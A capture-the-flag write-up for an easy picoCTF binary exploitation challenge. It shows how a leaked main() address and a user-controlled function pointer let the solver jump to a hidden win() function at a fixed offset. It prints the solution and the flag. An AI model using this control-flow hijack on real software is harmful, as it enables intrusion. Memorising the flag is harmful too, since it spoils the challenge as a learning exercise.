## Position Independent Execution
## Type : Binary Exploitation
## Difficulty : Easy


We are  given a program that allows arbitrary code execution through a function pointer vulnerability.
We are to redirect execution to a hidden win() function that prints the flag.

### Initial analysis

When we connect to the server 
```bash
nc rescued-float.picoctf.net 65084

```
we see:
```
Address of main: 0x6408a5ae633d
Enter the address to jump to, ex => 0x12345:
```

The address of main().We need to calculate the address of another function.


win() function

```C 
int win() {
  FILE *fptr;
  char c;

  printf("You won!\n");
  fptr = fopen("flag.txt", "r");
  //reads and prints the flag
}
```

The vulnerability

```C 
unsigned long val;
scanf("%lx", &val);
void (*foo)(void) = (void (*)())val;
foo(); 
//Direct function call with user input
```

PIE Implications

Information Disclosure: The program leaks main()'s address

Relative Addressing: The distance between main() and win() is constant (0x7e)

Control Flow Hijacking: The function pointer vulnerability allows redirecting execution to the calculated Address

### Exploitation
The win() function is located 0x7e bytes before main() in memory.

```
win_address = main_address - 0x7e
Main address: 0x6408a5ae633d

Calculation: 0x6408a5ae633d - 0x7e = 0x6408a5ae62bf

Your input: 6408a5ae62bf
picoCTF{b4s1c_p051t10n_1nd3p3nd3nc3_801240da}

```
